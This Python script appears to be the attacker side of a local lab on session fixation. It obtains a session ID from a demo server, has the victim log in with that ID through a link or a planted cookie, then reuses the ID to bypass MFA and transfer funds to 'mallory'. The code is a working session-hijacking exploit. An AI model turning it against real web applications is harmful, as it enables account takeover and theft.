import argparse
import hashlib
import re

import requests

ap = argparse.ArgumentParser()
ap.add_argument("--port", type=int, default=5000)
ap.add_argument("--profile", default="vulnerable", help="must match the server's --profile (cookie name)")
ap.add_argument("--mode", choices=["link", "cookie"], default="link", help="how the ID reaches the victim")
ap.add_argument("--transfer", type=int, default=0, metavar="AMOUNT", help="after a hijack, send AMOUNT to mallory")
args = ap.parse_args()

# The attacker uses 127.0.0.1: on Windows "localhost" can cost ~2 s per request
# (IPv6 tried first). The victim's browser must use localhost, as in run.py.
base = f"http://127.0.0.1:{args.port}"
victim_base = f"http://localhost:{args.port}"
cookie = f"sid_{args.profile}"


def balance(html):
    return int(re.search(r"\$([\d,]+)</div>", html).group(1).replace(",", ""))


r = requests.get(f"{base}/login", allow_redirects=False, timeout=5)
m = re.search(rf"{cookie}=([^;]+)", r.headers.get("Set-Cookie", ""))
if not m:
    raise SystemExit(f"No {cookie} cookie received - is --profile correct?")
sid = m.group(1)
# Send the cookie by hand (requests won't send a Secure cookie over http).
headers = {"Cookie": f"{cookie}={sid}"}
print(f"\n[attacker] Got session ID: {sid}")
print(f"[attacker] Its fingerprint: {hashlib.sha256(sid.encode()).hexdigest()[:10]}")
if args.mode == "link":
    print("[attacker] Send this link to the victim:\n")
    print(f"    {victim_base}/login?sid={sid}\n")
else:
    print("[attacker] Plant it in the victim's browser:\n")
    print(f"    1. Open {victim_base}/login")
    print(f"    2. Inspect > Application > Cookies: set the value of {cookie} to")
    print(f"       {sid}")
    print("    3. Reload. The banner fingerprint must now match the one above.\n")
input("[attacker] Press Enter after the victim has logged in AND completed MFA... ")

r = requests.get(f"{base}/dashboard", headers=headers, allow_redirects=False, timeout=5)
if r.status_code == 200 and "Welcome," in r.text:
    who = re.search(r"Welcome, (\w+)", r.text).group(1)
    before = balance(r.text)
    print(f"\n[attacker] HIJACKED: logged in as {who}, balance ${before:,}. MFA never asked.")
    if args.transfer:
        requests.post(f"{base}/transfer", headers=headers, allow_redirects=False, timeout=5,
                      data={"to": "mallory", "amount": args.transfer})
        after = balance(requests.get(f"{base}/dashboard", headers=headers, timeout=5).text)
        if after == before - args.transfer:
            print(f"[attacker] STOLEN: sent ${args.transfer:,} to mallory. Balance ${before:,} -> ${after:,}.")
        else:
            print(f"[attacker] Transfer refused; balance is ${after:,}.")
    print()
else:
    print(f"\n[attacker] FAILED: server answered {r.status_code} -> "
          f"{r.headers.get('Location', '')}. The planted ID is not authenticated.\n")
